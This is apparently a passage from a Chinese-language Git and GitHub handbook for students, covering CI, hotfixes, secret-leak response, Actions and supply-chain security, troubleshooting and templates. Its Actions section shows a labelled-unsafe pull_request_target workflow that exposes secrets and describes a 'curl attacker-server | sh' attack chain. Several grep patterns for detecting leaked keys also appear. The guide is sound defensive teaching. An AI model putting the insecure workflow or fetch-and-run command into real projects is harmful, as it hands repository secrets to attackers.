4. **持续更新**：绿色贡献方块（Contribution Graph）是最直观的努力证明，别让它断掉。

---

## 场景 9 自动化与 CI

### 最小可用的 Python CI

`.github/workflows/ci.yml`：

```yaml
name: CI

on:
  push:
    branches: [main]
  pull_request:
    branches: [main]

# 安全实践：默认最小权限
permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    strategy:
      matrix:
        python-version: ["3.10", "3.11", "3.12"]

    steps:
      - uses: actions/checkout@v4

      - name: 安装依赖
        run: |
          python -m pip install --upgrade pip
          pip install -r requirements.txt

      - name: 代码检查
        run: |
          pip install ruff
          ruff check .

      - name: 运行测试
        run: |
          pip install pytest pytest-cov
          pytest --cov=. --cov-report=term
```

**然后在分支保护里勾选 "Require status checks to pass" 并选择 `test`**——从此测试不过的 PR 无法合并。

### GitHub Pages（免费静态站点）

```yaml
name: Deploy to Pages
on:
  push:
    branches: [main]
permissions:
  contents: read
  pages: write
  id-token: write
jobs:
  deploy:
    runs-on: ubuntu-latest
    environment:
      name: github-pages
    steps:
      - uses: actions/checkout@v4
      - uses: actions/configure-pages@v5
      - run: pip install mkdocs && mkdocs build
      - uses: actions/upload-pages-artifact@v3
        with:
          path: site
```

### 【安全】使用 Actions 的三条铁律

见 [4.4 节](#44-github-actions-安全实践)——**这是本章最重要的安全内容之一**。

---

## 场景 10 紧急修复（Hotfix）

线上发现严重 bug，需要立刻修复，但主干分支正在开发新功能。

```bash
# 1. 从"生产环境对应的 tag"切出 hotfix 分支
git switch -c hotfix/payment-crash v1.2.0

# 2. 修复 + 提交
git add src/payment.py
git commit -m "hotfix: 修复支付回调未校验签名导致的安全问题

CVE 关联 / 安全公告链接
影响版本：v1.2.0
修复方式：增加 HMAC 签名验证"

# 3. 打标签并推送
git tag -a v1.2.1 -m "紧急修复：支付回调签名校验"
git push origin hotfix/payment-crash --tags

# 4. 同时向两个分支提 PR（关键！）
#    PR #1: hotfix/payment-crash → main      （主干立刻拿到修复）
#    PR #2: hotfix/payment-crash → develop   （开发线也拿到修复）

# 5. 合并后清理
git switch main && git pull
git branch -d hotfix/payment-crash
```

**要点**：hotfix 必须同时合入**主干和开发线**，否则下次版本发布时修复会丢失。

---

# 第 4 部分 安全与隐私

> **这一部分是本手册与普通 Git 教程最大的区别。**
>
> GitHub 是一个**公开互联网服务**：公开仓库的内容任何人、任何爬虫随时可读，且**一旦推送，几乎不可能真正撤回**。
>
> 真实后果不是"被人围观"，而是：API Key 被盗刷、云账户被接管、数据库被删、作业抄袭、考试泄题、身份证信息被用于诈骗。

---

## 4.1 密钥与凭证泄露

### 为什么会泄露

| 泄露途径 | 发生频率 | 后果 |
|---|---|---|
| `.env` 被提交 | ★★★★★ | 全部配置泄露 |
| 硬编码 API Key | ★★★★☆ | 单个服务被滥用 |
| 提交了 `id_rsa` / `*.pem` 私钥 | ★★★☆☆ | 身份被冒用 |
| 数据库 dump / 导出 CSV 含真实数据 | ★★★☆☆ | 用户隐私泄露 |
| 调试日志打印了完整配置 | ★★☆☆☆ | 同上 |
| fork 了含密钥的公开仓库 | ★★☆☆☆ | 密钥扩散 |

### 事故处置 SOP：发现密钥已推送，5 步内必须做完

> ⚠️ **第 0 原则：删除文件 ≠ 解决问题。** 密钥一旦推送到公开仓库，GitHub 的合作伙伴会自动收到告警，通常在**几分钟内**被恶意利用。

```bash
# ── 第 1 步：立刻吊销密钥（最高优先级，5 分钟内）
#    打开对应服务的控制台：
#      OpenAI   → https://platform.openai.com/settings/api-keys → Delete
#      AWS      → https://console.aws.amazon.com/iam/home#/security_iamcredential → Deactivate
#      GitHub   → https://github.com/settings/tokens → Revoke
#      数据库    → 修改密码
#    ⛔ 不要跳过这步去做第 2 步！
#    （如果 public repo 有 Secret Scanning，可看到告警与自动吊销通知）

# ── 第 2 步：生成新密钥，更新到所有使用它的地方
#    本地 .env、服务器环境变量、CI Secrets、协作者的本地配置

# ── 第 3 步：排查是否被滥用（很多人跳过这步，然后被追责）
#    AWS     → CloudTrail 查异常 API 调用
#    云服务商 → 账单是否异常，资源是否被创建
#    GitHub  → https://github.com/settings/security-log 查看异常活动

# ── 第 4 步：清理 Git 历史（视情况）
#    仅当仓库从未被公开，且确认可以安全重写历史时：
#    git filter-repo --path .env --invert-paths
#    git push --force --mirror
#    ⚠️ 重写历史会让所有协作者必须重新 clone，风险高。
#    如果密钥已吊销，第 4 步通常【不必要】——吊销比重写历史更重要。

# ── 第 5 步：记录与复盘
#    写一份简短的复盘：怎么泄露的、怎么发现的、怎么改进的
```

**关于 GitHub 自带的防护（已核对官方文档）**：

| 功能 | 免费账户的适用范围 |
|---|---|
| **Secret scanning（密钥扫描）** | **公开仓库自动启用，免费** |
| **Push protection（推送保护）** | 个人账户级，**默认开启**，会拦截向公开仓库推送的已知格式密钥 |
| **Push protection for users** | 默认开，可在个人设置中关闭（**不建议关**） |
| 私有仓库的 Secret scanning / Push protection | 需 GitHub Secret Protection（Team / Enterprise Cloud 付费） |

> 💡 **好消息**：即使学生用免费账户，只要仓库是**公开的**，密钥推送时就会被自动拦截，会收到告警邮件。**私有仓库没有这层保护**，所以私有仓库更要靠自己写好 `.gitignore`。

### 本地提交前的拦截（强烈推荐）

**方案一：pre-commit 框架（推荐）**

```bash
pip install pre-commit
```

`.pre-commit-config.yaml`：
```yaml
repos:
  - repo: https://github.com/gitleaks/gitleaks
    rev: v8.24.0          # 版本号请以仓库最新 release 为准
    hooks:
      - id: gitleaks

  - repo: https://github.com/pre-commit/pre-commit-hooks
    rev: v5.0.0
    hooks:
      - id: end-of-file-fixer
      - id: trailing-whitespace
      - id: check-yaml
      - id: check-added-large-files
        args: ['--maxkb=500']
```

启用：
```bash
pre-commit install        # 之后每次 commit 自动运行
pre-commit run --all-files  # 手动扫描整个历史
```

> 注：gitleaks 的子命令在不同大版本间有过变化（`protect` → `git`）。安装后请用 `gitleaks --help` 确认当前版本的用法。

**方案二：手动检查（零依赖，至少要做）**

```bash
# 每次 commit 前扫一眼暂存区内容
git diff --staged

# 搜索常见密钥特征
git diff --staged | grep -nEi "(api[_-]?key|secret|password|token|BEGIN .*PRIVATE KEY|AKIA[0-9A-Z]{16})"

# 检查是否误加了不该加的文件
git status --short
```

**方案三：让 Git 帮你记住**

```bash
# 全局忽略（对所有仓库生效，强烈推荐）
git config --global core.excludesfile ~/.gitignore_global
echo ".env" >> ~/.gitignore_global
echo "*.pem" >> ~/.gitignore_global
echo "*.key" >> ~/.gitignore_global
echo ".DS_Store" >> ~/.gitignore_global
echo "__pycache__/" >> ~/.gitignore_global
```

### 已提交的文件想反悔

**文件已提交但还没 push**：
```bash
git rm --cached .env          # 从索引移除，但保留本地文件
git commit -m "chore: 停止跟踪 .env"
echo ".env" >> .gitignore
```

**文件已 push 到私有仓库、且你确定可以重写历史**：
```bash
pip install git-filter-repo
git filter-repo --path .env --invert-paths
git push --force --mirror
# 协作者必须重新 clone（这是重写历史的代价）
```

**文件已 push 到公开仓库**：
> 删文件、删仓库、删账号都**无法阻止已经被爬虫抓走的内容**。唯一有效的补救是**立刻吊销密钥**。此时清理历史只是卫生问题，不是安全措施。

---

## 4.2 账号安全

### 安全配置优先级表

| 项目 | 优先级 | 说明 |
|---|---|---|
| **两步验证（2FA）** | ★★★★★ | **必开**。账号被接管 = 你的名义给别人发恶意代码 |
| **专用邮箱 + noreply** | ★★★★★ | 阻止邮箱爬取与关联 |
| **SSH 密钥设 passphrase** | ★★★★☆ | 私钥泄露也难以利用 |
| **PAT 最小权限** | ★★★★☆ | 每类操作单独一个 token |
| **不用主密码复用** | ★★★★☆ | GitHub 密码绝不复用 |
| **恢复码离线保存** | ★★★☆☆ | 换手机/丢密钥时不至于panic |
| **定期检查登录活动** | ★★★☆☆ | <https://github.com/settings/security-log> |

### 令牌（Token）管理规范

**创建令牌时**：
- 一个用途一个 token（CI 用一个、脚本用一个、临时用临时的）
- 设定过期时间（90 天）
- Fine-grained token 限定 Specific repositories，不要选 "All repositories"
- 权限只勾必需的，读写分开

**日常管理**：

```bash
# 列出所有令牌（网页：https://github.com/settings/tokens）
gh auth status

# 定期审计：不认识的令牌立刻 Revoke
```

**养成习惯**：不用时立刻吊销。长期存活的令牌 = 长期敞开的门。

### 账号被劫持的应急

```bash
# 1. 立即改密码
# 2. 立即吊销所有 PAT 和 SSH 密钥
#    https://github.com/settings/tokens  → Revoke all
#    https://github.com/settings/keys    → Delete all
# 3. 检查并删除可疑的仓库、协作者
#    https://github.com/settings/repositories
# 4. 检查安全日志
#    https://github.com/settings/security-log
# 5. 通知受影响的人："我的 GitHub 账号曾被劫持，请忽略该时段来自我的任何通知"
```

### GitHub 官方安全功能（免费可用）

| 功能 | 免费账户 | 用途 |
|---|---|---|
| Dependabot alerts | ✅ 所有仓库 | 提示依赖中的已知漏洞 |
| Dependency graph | ✅ | 依赖可视化，可导出 SBOM |
| Security policy | ✅ | `SECURITY.md`，告知漏洞如何私下报告 |
| Two-factor authentication | ✅ | 账号保护 |
| Secret scanning | ✅ 公开仓库 | 检测已泄露密钥 |
| Push protection | ✅ 默认开启 | 阻止密钥推送 |
| Code scanning | ✅ 公开仓库 | CodeQL 静态分析 |
| Dependency review | ✅ 公开仓库 | PR 中提示不安全的依赖变更 |

---

## 4.3 隐私保护清单

### 🚫 绝对不能提交的内容

**个人身份信息（受法律保护）**

| 内容 | 风险 |
|---|---|
| 身份证号、护照号、学号 | 可被用于身份盗用、贷款、诈骗 |
| 成绩单、录取通知书、证件照片 | 个人隐私 + 学术不端证据 |
| 家庭住址、身份证照片、证件照 | 电信诈骗高发信息 |
| 人脸图像、声音录音 | **生物识别信息 = 敏感个人信息**（《个人信息保护法》第 28 条） |
| 医疗记录、心理评估 | 敏感个人信息 |
| 其他同学的真实姓名、联系方式、简历 | 侵犯他人隐私，可能构成侵权 |

**数据与业务信息**

| 内容 | 风险 |
|---|---|
| 数据库 dump（`.sql`）、导出 CSV（含真实用户数据） | 用户个人信息泄露 |
| 爬取的数据集（未经授权） | 违反数据源许可与法律 |
| 课程试题、往年真题、参考答案 | 考试泄题，严重的取消成绩/处分 |
| 导师/实验室的未公开科研数据 | 侵犯知识产权与他人成果 |
| 实习单位内部代码、客户资料 | 违反劳动合同，可能法律追责 |
| 内网地址、服务器拓扑、VPN 配置 | 攻击面信息泄露 |
| 商业计划的商业敏感部分 | 商业秘密 |

**如果确实需要这些数据来开发怎么办？**

1. **匿名化 / 脱敏**：把 `张三 13800138000` 换成 `用户A 138****8000`
2. **合成数据**：用脚本生成假数据（faker 库），不用真实数据
3. **只提交 schema 和少量样例**：提交 `schema.sql` + `sample_5rows.csv`，不提交完整 dump
4. **改用示例配置**：`.env.example`（见 1.6 节）

### GitHub 上的隐私设置

**仓库可见性选择**：

| 内容 | 建议可见性 |
|---|---|
| 课程作业、考试项目、未发布的研究 | **Private 私有** |
| 已完成的作品集、想展示能力的项目 | **Public 公开** |
| 毕业设计（部分企业要求保密） | 遵循学校/企业规定，**默认私有** |
| 任何含个人数据的东西 | **Private**，且检查是否已进入公开历史 |

> ⚠️ **特别注意**：GitHub 的私有仓库**不等于**私密保险箱。私有仓库的协作者、你能添加的人、组织管理员都可以看到。另外，若仓库设置了公开的 Sponsors/Actions/Pages 功能，部分内容可能被意外公开。

**设置为私有后，务必检查**：

```
Settings → General → Danger Zone
  ⛔ ⛔ ⛔ 这些地方显示 Public，说明仓库已被公开过 ⛔ ⛔ ⛔

- [ ] 仓库当前是 Private
- [ ] 没有勾选 "Disallow all edits and collaborative commits"
- [ ] Actions 权限符合预期（Settings → Actions → General）
- [ ] 仓库描述、Topics 中没有敏感信息
```

### 保护隐私的日常习惯

```bash
# ① 所有项目先建 .gitignore，再 git add
# ② 用 git add -p 精确控制每次提交的内容
# ③ git commit 前必看 git diff --staged
# ④ 敏感配置放 .env，不硬编码
# ⑤ 用 noreply 邮箱提交
# ⑥ 定期检查：本地是否有不该被跟踪的文件
git ls-files | grep -iE "\.(pem|key|p12|pfx|env)$"
```

**一次深度自查**：

```bash
# 在已克隆的仓库里运行，检查历史上是否曾有敏感文件
git log --all --diff-filter=A --name-only | \
  grep -iE "\.(pem|key|p12|pfx|crt)$|^\.env$|id_rsa|credential" | sort -u
```

有输出 = 历史上曾经提交过这些文件 → 按 4.1 节 SOP 处理。

---

## 4.4 GitHub Actions 安全实践

> **GitHub Actions 是最容易造成"全仓库沦陷"的入口。** 因为它有**写权限**、**能读 Secrets**、而且**默认对来自 fork 的 PR 也会运行**。

### 危险一：`pull_request_target` + checkout 外部代码 ❌ 绝对禁止

这是一个真实存在的高危组合：

```yaml
# ❌ 极度危险，绝不要这样写
on: pull_request_target        # 以仓库权限运行，可读写 Secrets
jobs:
  build:
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}   # 拉取并运行攻击者的代码
      - run: npm install
      - run: cat ${{ secrets.MY_SECRET }} > /tmp/x         # Secrets 被窃取
```

**攻击链**：任何人都能向你的公开仓库提一个 PR，PR 里放一段 `package.json` 的 postinstall 脚本或 Makefile，执行 `curl 攻击者服务器 | sh` —— 你的仓库 Secrets 全部落入攻击者手中，且**是自动的、无需你点击任何按钮**。

**正确做法**：

```yaml
# ✅ 安全：pull_request 事件下运行，Secrets 不可用（对 fork PR）
on:
  pull_request:
    branches: [main]

permissions:
  contents: read          # 显式最小权限

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4        # 不要 checkout 外部 PR 的分支
      - run: pip install -r requirements.txt
      - run: pytest
```

**若确实需要 Secrets**（如内部部署）：
- 只用 `push` / `workflow_dispatch` 触发，不用于处理外部 PR
- 或将 Secrets 配置在另一个私有仓库的 workflow 中

### 危险二：默认权限过宽

GitHub 曾把 Actions 默认权限设为"读写"，现部分组织已收紧。**无论如何都要显式声明**：

```yaml
permissions:
  contents: read          # 只读
  # 需要什么就明确加什么，不要靠默认
```

### 危险三：使用未经审查的第三方 Action

```yaml
# ❌ 风险：Action 仓库被入侵，你的 CI 立刻被接管
- uses: someone/unknown-action@main

# ✅ 更安全：固定到 commit SHA（不可变的完整哈希）
- uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683  # v4.2.2
```

固定 SHA 后用注释标注版本，方便人看。查 SHA 的方式：在该 Action 仓库的 Releases 页面复制完整提交哈希。

### 危险四：日志泄露

```bash
# ❌ 千万别在 workflow 里这么写
echo "DEBUG: token=${{ secrets.MY_TOKEN }}"
run: echo "Password is $PASSWORD"

# ✅ 需要调试时，先在 Secrets 里配置测试值；或手动加星号
run: echo "Password is ${PASSWORD:0:4}****"
```

> GitHub 会自动把已注册的 Secret 在日志中替换为 `***`，但**通过拼接、base64、拆分再还原**等方式可以绕过脱敏。凡是能绕过的，就等于没保护。

### Actions 安全检查清单

- [ ] 所有 `on:` 触发器中**没有** `pull_request_target` + 外部 checkout 的组合
- [ ] 每个 workflow 顶部有显式 `permissions`，默认 `contents: read`
- [ ] 第三方 Action 固定到 commit SHA
- [ ] 日志中不打印密钥、令牌、密码
- [ ] Secrets 存在 `Settings → Secrets and variables → Actions`，**不在**仓库文件里
- [ ] 定期在 <https://github.com/settings/apps> 审查已授权的 OAuth 应用

---

## 4.5 依赖与供应链安全

### 启用 Dependabot

仓库 `Settings → Code security and analysis → Dependabot alerts` ✅

```yaml
# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: "pip"
    directory: "/"
    schedule:
      interval: "weekly"
  - package-ecosystem: "github-actions"
    directory: "/"
    schedule:
      interval: "weekly"
```

### 使用第三方依赖的安全习惯

1. **优先使用官方源**，PyPI / npm 上的包下载量高、被审查多。
2. **检查下载量与更新时间**：一个昨天才出现、周下载量 3 的包要警惕（可能是投毒包）。
3. **拼写要核对**：`reqeusts`、`python-dateutil` vs `python-dateutill` —— 拼错的包名可能被恶意抢注。
4. **锁定版本**：提交 `requirements.txt` 时用 `pip freeze` 固定版本；Node 项目**必须**提交 `package-lock.json`。
5. **不要执行来源不明的脚本**，尤其是要求你 `curl xxx.sh | bash` 的"一键安装"教程。
6. **定期清理**：`pip list --outdated` / `npm outdated`，删掉已不用的依赖（依赖越多攻击面越大）。

---

## 4.6 开源许可与学术诚信

### 选择许可证

| 许可证 | 允许商业使用 | 修改后可闭源分发 | 说明 |
|---|---|---|---|
| **MIT** | ✅ | ✅ | 最宽松，最常用 |
| **Apache-2.0** | ✅ | ✅ | 额外提供专利授权，企业友好 |
| **BSD-3-Clause** | ✅ | ✅ | 同 MIT 类似 |
| **GPL-3.0** | ✅ | ❌ | 传染性：衍生作品必须同样开源 |
| **AGPL-3.0** | ✅ | ❌ | 传染性更强，网络服务也适用 |

**学生作业的实用建议**：

- 想让别人自由使用你的作品 → **MIT**
- 不想公开但想声明保留权利 → **"仅供学习使用，保留所有权利"**（非标准许可证，法律效力弱，慎用）
- 课程作业 → 严格按课程要求，通常**不添加 LICENSE 或声明保密**

`LICENSE` 文件写法（MIT）：

```
MIT License

Copyright (c) 2026 你的姓名

Permission is hereby granted, free of charge, to any person obtaining a copy
of this software and associated documentation files (the "Software"), to deal
in the Software without restriction, ... （标准全文见 https://opensource.org/licenses/MIT）
```

### 学术诚信

**开源 ≠ 无限制使用。** 使用他人代码时的义务：

1. **保留原作者的版权声明和许可证**
2. **在 README 中注明来源**（这是最容易忘、也最容易惹麻烦的一条）
3. **遵守许可证的具体要求**（GPL 要求衍生作品开源）

**推荐写法**：

```markdown
## 致谢 / 第三方代码

本项目使用了以下开源组件，特此致谢：

| 组件 | 来源 | 许可证 | 用途 |
|---|---|---|---|
| FastAPI | https://github.com/tiangolo/fastapi | MIT | Web 框架 |
| 示例数据 | https://example.com/dataset | CC BY 4.0 | 测试数据 |

> 注：上述组件的版权仍归原作者所有。
```

**引用他人思路/算法**（不直接抄代码）也应注明出处。学术不端在多数高校的后果远重于技术问题。

---

## 4.7 仓库安全自检清单（每学期做一次）

对每个仓库运行：

```bash
# ── 检查 1：是否有敏感文件被跟踪
git ls-files | grep -iE "\.(pem|key|p12|pfx|keystore)$|^\.env$|id_rsa|credential|\.sqlite3?$|\.db$"

# ── 检查 2：历史中是否曾出现过
git log --all --diff-filter=A --name-only | \
  grep -iE "\.(pem|key|p12|pfx)$|^\.env$|id_rsa|credentials" | sort -u

# ── 检查 3：源码中是否有硬编码的密钥
grep -rInE "(api[_-]?key|secret|password|passwd|token|appid|app_secret)\s*[=:]\s*['\"][^'\"]{8,}" \
  --exclude-dir={.git,node_modules,.venv} .

# ── 检查 4：.gitignore 是否覆盖了关键项
cat .gitignore | grep -E "^\.env|^\*\.pem|^__pycache__"

# ── 检查 5：仓库体积（>100MB 说明可能误提交了大文件）
du -sh .git

# ── 检查 6：Actions 权限
grep -A5 "permissions:" .github/workflows/*.yml
```

**人工检查**（工具查不出来的）：

- [ ] 仓库可见性符合预期（未发布的东西是 Private）
- [ ] README 中没有真实姓名、学号、内部项目名
- [ ] 代码中没有硬编码的服务器地址、数据库地址
- [ ] 没有提交他人代码而未注明来源
- [ ] 协作者列表都是应该知道这个项目的人
- [ ] GitHub 账号已开启 2FA
- [ ] 仓库主页截图检查：标签、Issue 里没有敏感信息

---

# 第 5 部分 常见问题排查

## 5.1 推送相关

### `Permission denied (publickey)`

```bash
# 原因：SSH 密钥没配置或没被加载
ssh -vT git@github.com        # -v 看详细过程

# 排查：
ls ~/.ssh/id_ed25519*        # 密钥存在吗？
cat ~/.ssh/id_ed25519.pub     # 公钥是否已添加到 GitHub？
eval $(ssh-agent -s)          # 启动 ssh-agent
ssh-add ~/.ssh/id_ed25519    # 加载带口令的密钥
```

### `remote origin already exists`

```bash
# 修改远程地址
git remote set-url origin https://github.com/正确/地址.git

# 查看当前地址
git remote -v
```

### `rejected: non-fast-forward`

```bash
# 原因：远端有你本地没有的提交
git pull --rebase origin main   # 用 rebase 拉取，保持历史整洁
git push
```

### `error: failed to push some refs`（分支被保护）

```
remote: error: GH006: Protected branch update failed for refs/heads/main
```

**原因**：你试图直接 push 到受保护的 `main` 分支。
**解决**：新建分支 → push → 开 PR。

```bash
git switch -c feature/xxx
git push -u origin feature/xxx
```

## 5.2 撤销相关

### `git push -f` 被拒绝

```bash
# 原因：main 被保护，或别人已经推了新提交
# 正确做法：不要 force push，改用：
git pull --rebase
git push
```

> ⚠️ **永远不要对共享分支使用 `git push -f`。** 它会抹掉同事的工作。只有在维护自己独占的分支、且已确认无人协作时才可以。

### 推送了敏感文件想反悔

见 [4.1 节事故处置 SOP](#41-密钥与凭证泄露)。**先吊销密钥，再考虑清历史。**

### 提交到错误的分支

```bash
# 把这次提交从当前分支移走
git reset --soft HEAD~1        # 提交回到暂存区
git switch -c 正确的分支名
git commit -m "原来的信息"
git branch -d 原分支名
```

## 5.3 环境相关

### 换了电脑后 SSH 不通

**用 `gh auth login` 重新配置最快。** 或者重新生成密钥并添加到 GitHub。

### 装了 Node 20 但项目要 Node 18

在项目根目录建 `.nvmrc` 文件写入版本号，提交它。其他人 `nvm use` 即可切换。Python 项目用 `.python-version` + `uv`。

### `venv` 被提交进仓库

```bash
git rm -r --cached .venv       # 从索引移除，保留本地文件
echo ".venv/" >> .gitignore
git commit -m "chore: 停止跟踪虚拟环境目录"
```

## 5.4 GitHub 网页相关

### 仓库意外变公开了

```
Settings → General → Danger Zone
→ Change repository visibility → Change visibility → Change to private
```

⚠️ **注意**：GitHub 不会删除已被搜索引擎缓存或已 fork 的内容。若仓库曾公开过敏感信息，**改回私有没有用**，必须按 4.1 SOP 处理。

### PR 显示 "This branch has conflicts"

本地解决：
```bash
git switch feature/xxx
git fetch origin
git merge origin/main       # 或 git rebase origin/main
# 解决冲突后
git push                     # PR 自动更新
```

### 如何撤销一个已合并的 PR

```bash
# 用 Revert 创建反向提交（推荐，不改写历史）
git switch main
git revert <合并提交的哈希>
git push
```

### fork 的仓库落后于上游

```bash
git remote add upstream https://github.com/原作者/仓库.git
git fetch upstream
git switch main
git merge upstream/main
git push origin main
```

---

# 第 6 部分 命令速查表

## 6.1 仓库与远程

```bash
git clone <url>                        # 克隆仓库
git init                               # 初始化新仓库
git init -b main                       # 初始化并指定主分支名
git remote -v                          # 查看远程地址
git remote add origin <url>            # 添加远程仓库
git remote set-url origin <url>        # 修改远程地址
git remote remove origin               # 移除远程
```

## 6.2 日常循环

```bash
git status -sb                          # 状态（最常用）
git switch -c <分支名>                  # 建并切换分支
git switch <分支名>                     # 切换分支
git add .                               # 暂存全部改动
git add -p                              # 逐块暂存（推荐）
git add <文件>                          # 暂存指定文件
git restore <文件>                      # 撤销工作区修改
git restore --staged <文件>              # 取消暂存
git diff                                # 看未暂存改动
git diff --staged                       # 看已暂存改动
git commit -m "信息"                    # 提交
git commit --amend -m "信息"             # 修改上次提交
git pull                                # 拉取并合并
git pull --rebase                       # 拉取并变基
git push                                # 推送
git push -u origin <分支>               # 推送并建立追踪
git fetch                               # 下载但不合并
```

## 6.3 撤销与救回

```bash
git reset --soft HEAD~1        # 撤销上次提交，保留改动在暂存区
git reset --mixed HEAD~1       # 撤销上次提交，改动留在工作区
git reset --hard HEAD~1        # 撤销上次提交，改动丢弃 ⚠️
git revert <哈希>              # 用新提交抵消旧提交（已推送的用这个）
git reflog                     # 查看所有 HEAD 移动（救命用）
git cherry-pick <哈希>          # 把某个提交摘到当前分支
git stash                       # 临时收起改动
git stash pop                   # 取出收起的改动
git restore --source=<分支> <文件>   # 从其他分支取回文件
```

## 6.4 查看历史

```bash
git log --oneline --graph --all   # 图形化历史
git log -p <文件>                  # 某文件的变更历史
git log --author="姓名"            # 按作者过滤
git log --since="2 weeks ago"      # 近期提交
git blame <文件>                    # 每行是谁什么时候改的
git show <哈希>                     # 查看某次提交的详情
```

## 6.5 GitHub CLI

```bash
gh auth login                     # 登录并自动配置
gh auth status                    # 查看登录状态
gh repo clone <仓库>
gh repo create <名称> --private --source=. --push   # 建私有仓库并推送
gh pr create --fill               # 创建 PR
gh pr list                        # 列出 PR
gh pr checkout <编号>              # 检出 PR 到本地
gh pr merge <编号> --squash        # 合并 PR
gh issue create --title "..." --body "..."
gh issue list --label bug
gh release create v1.0.0 --notes "..."
gh secret set NAME                # 设置 Actions Secret
gh run list                       # 查看 Actions 运行
gh auth refresh -s workflow       # 补充 workflow 权限
```

---

# 附录：模板与清单

## 附录 A：README 模板

```markdown
<div align="center">
  <h1>项目名称</h1>
  <p>一句话说清这个项目做什么、解决什么问题</p>
  <p>
    <img src="https://img.shields.io/badge/license-MIT-green" alt="License">
    <img src="https://img.shields.io/badge/python-3.10+-blue" alt="Python">
  </p>
</div>

## 📸 预览
> 放一张截图或 GIF，让人 3 秒内知道这是什么

![预览图](docs/screenshot.png)

## ✨ 功能特性
- 核心功能 1
- 核心功能 2
- 核心功能 3

## 🛠 技术栈
| 类别 | 技术 |
|---|---|
| 语言 | Python 3.11 |
| 框架 | FastAPI |
| 数据库 | PostgreSQL 15 |
| 部署 | Docker Compose |

## 🚀 快速开始

### 环境要求
- Python >= 3.10
- Docker >= 24

### 安装
\`\`\`bash
git clone https://github.com/用户名/项目名.git
cd 项目名
\`\`\`

### 配置
\`\`\`bash
cp .env.example .env
# 编辑 .env，填入你的配置（.env 不要提交）
\`\`\`

### 运行
\`\`\`bash
docker compose up -d      # 启动服务
\`\`\`

访问 http://localhost:8000

## 📁 项目结构
\`\`\`
项目名/
├── src/           # 源代码
├── tests/         # 测试
├── docs/          # 文档
├── .github/       # CI 与模板
└── README.md
\`\`\`

## 📝 使用方法
...

## 🤝 贡献指南
欢迎提交 PR！请阅读 [CONTRIBUTING.md](CONTRIBUTING.md)。

## 📄 许可证
本项目采用 [MIT 许可证](LICENSE)。

## 👥 致谢
- 课程：《XXX》
- 使用的开源组件：[表格列出]
```

> ⚠️ **README 里不要写**：真实姓名、学号、内网地址、未公开的功能规划、未获授权的第三方素材。

---

## 附录 B gitignore 模板

```gitignore
# ════════════════════════════════════════
#  密钥与敏感配置（最高优先级，放最前面）
# ════════════════════════════════════════
.env
.env.*
!.env.example
*.pem
*.key
*.p12
*.pfx
*.keystore
id_rsa
id_ed25519
secrets/
credentials*.json
*.crt
config/local*.yml

# ════════════════════════════════════════
#  数据库与数据文件
# ════════════════════════════════════════
*.db
*.sqlite
*.sqlite3
*.sql.gz
data/
datasets/
*.parquet
*.arrow

# ════════════════════════════════════════
#  Python
# ════════════════════════════════════════
__pycache__/
*.py[cod]
*.egg-info/
.eggs/
build/
dist/
.venv/
venv/
env/
.pytest_cache/
.mypy_cache/
.ruff_cache/
.coverage
coverage.xml
htmlcov/
*.ipynb_checkpoints

# ════════════════════════════════════════
#  Node / 前端
# ════════════════════════════════════════
node_modules/
.next/
.nuxt/
dist/
build/
*.tsbuildinfo
npm-debug.log*
yarn-error.log*
pnpm-debug.log*

# ════════════════════════════════════════
#  Java / JVM
# ════════════════════════════════════════
target/
*.class
*.jar
!.mvn/wrapper/maven-wrapper.jar
.gradle/

# ════════════════════════════════════════
#  IDE 与编辑器
# ════════════════════════════════════════
.idea/
.vscode/
*.swp
*.swo
*~

# ════════════════════════════════════════
#  操作系统
# ════════════════════════════════════════
.DS_Store
.DS_Store?
._*
.Spotlight-V100
.Trashes
Thumbs.db
desktop.ini

# ════════════════════════════════════════
#  日志与临时文件
# ════════════════════════════════════════
*.log
logs/
tmp/
temp/
*.swp

# ════════════════════════════════════════
#  大文件（用 Git LFS 另行管理）
# ════════════════════════════════════════
*.zip
*.tar.gz
*.7z
*.mp4
*.mov
```

> **提示**：可用 <https://www.toptal.com/developers/gitignore> 按语言生成完整版本。

---

## 附录 C：.env.example 模板

```bash
# ============================================
#  复制为 .env 后填写真实值
#  cp .env.example .env
#  ⚠️ .env 永远不要提交到 Git
# ============================================

# ---- 应用 ----
APP_NAME=my-project
APP_ENV=development
DEBUG=True
APP_SECRET_KEY=            # 生成：python -c "import secrets; print(secrets.token_hex(32))"
APP_PORT=8000

# ---- 数据库 ----
# 格式：协议://用户名:密码@主机:端口/库名
DATABASE_URL=postgresql://username:password@localhost:5432/dbname
DB_HOST=localhost
DB_PORT=5432
DB_NAME=dbname
DB_USER=username
DB_PASSWORD=

# ---- Redis ----
REDIS_URL=redis://localhost:6379/0

# ---- 第三方服务（API Key 从各平台控制台获取）----
OPENAI_API_KEY=
ANTHROPIC_API_KEY=
EMAIL_API_KEY=
SMS_API_KEY=

# ---- 对象存储 ----
OSS_ENDPOINT=
OSS_ACCESS_KEY_ID=
OSS_ACCESS_KEY_SECRET=
OSS_BUCKET=

# ---- 其他 ----
LOG_LEVEL=INFO
TIMEZONE=Asia/Shanghai
```

---

## 附录 D：CONTRIBUTING.md 模板（团队项目）

````markdown
# 贡献指南

感谢参与本项目！请在提交代码前阅读本文档。

## 环境准备
```bash
git clone <url>
cd <项目名>
# 按 README 的"快速开始"配置环境
```

## 分支规范
| 分支类型 | 命名 | 说明 |
|---|---|---|
| 主分支 | `main` | 始终可运行，禁止直接 push |
| 开发分支 | `develop` | 功能集成分支 |
| 功能分支 | `feature/<姓名>-<功能>` | |
| 修复分支 | `fix/<姓名>-<问题>` | |

## 工作流程
1. 从 `develop` 切出功能分支
2. 开发并自测
3. 提交 PR 到 `develop`，**至少 1 人 approve 后合并**
4. 合并方式选择 `Squash merge`（保持主分支历史整洁）

## 提交规范
遵循 [Conventional Commits](https://www.conventionalcommits.org/)：
```
feat(module): 新增用户登录功能
fix(module): 修复空指针异常

补充说明：为什么要这样改
Closes #123
```

## Code Review 要求
- 每次改动**只做一件事**
- 提交前自己先看一遍 diff
- 不得提交：密钥、真实数据、他人个人信息、大型二进制文件
- 保持函数短小，单个函数不超过 50 行

## 测试要求
- 新增功能必须附带单元测试
- 提交前本地测试必须全部通过：`pytest && ruff check .`

## 问题反馈
